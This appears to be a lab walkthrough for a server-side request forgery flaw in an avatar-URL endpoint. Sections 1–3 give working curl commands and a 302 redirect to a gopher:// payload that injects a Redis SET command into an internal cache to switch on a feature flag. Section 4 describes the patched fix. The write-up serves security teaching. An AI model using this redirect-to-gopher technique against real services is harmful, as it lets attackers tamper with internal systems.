# REST-VH-03 · The redirect protocols were left open

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

`solution.py` in this folder does every step: `python3 solution.py --password '<lab password>'`.

## 1. The endpoint and its layers

With an API key (**Settings → API keys**):

```
curl -X PUT -H "Authorization: Bearer $KEY" -H 'Content-Type: application/json' \
  -d '{"source": {"url": "http://cdn.brightpixel.example/img/maya-chen.png"}}' http://127.0.0.1:9080/api/v2/me/avatar
```

returns the new avatar. Probing shows three layers:

* `gopher://…`, `file://…` → *source.url must be an http or https URL.*
* `http://cache.nexalink.internal/`, `http://127.0.0.1/`, rebinding and `ip.oast.test` names → *source.url points to
  an address that is not allowed.* (resolved, checked and pinned)
* `http://cdn.brightpixel.example/` → *The source is not an image.* (no excerpt)

## 2. What happens after the first hop

A `302` from an allowed host is followed: `http://cdn.brightpixel.example/r?u=http://www.northwind-news.example/`
answers *The source is not an image.* after the redirect. libcurl has two protocol lists, and here only the redirect
list was set, to `all`.

## 3. Redirect to the cache

The cache (`cache.nexalink.internal:6379`) speaks plain text and its `default` user needs no password for
`nexalink.flags.*`. On the dashboard's **Exploit server** page (`/exploit`), create a file:

* path `/avatar.png`, status `302`
* header `Location: gopher://cache.nexalink.internal:6379/_SET%20nexalink.flags.larkspur.white_label%201%0D%0AQUIT%0D%0A`

Then:

```
curl -X PUT -H "Authorization: Bearer $KEY" -H 'Content-Type: application/json' \
  -d '{"source": {"url": "http://exploit.oast.test/avatar.png"}}' http://127.0.0.1:9080/api/v2/me/avatar
```

The answer is still *The source is not an image.*, but the cache already ran `SET`. **Settings → Workspace** now shows
*White label* as active, and the dashboard marks the lab solved.

## 4. What the patched build does

`SafeFetch` sets both `CURLOPT_PROTOCOLS_STR` and `CURLOPT_REDIR_PROTOCOLS_STR` to `http,https` and follows redirects
by hand, checking every `Location` like the first URL. The gopher redirect is refused (*We couldn't fetch that URL.*)
and the dashboard shows the attempt as **blocked**.
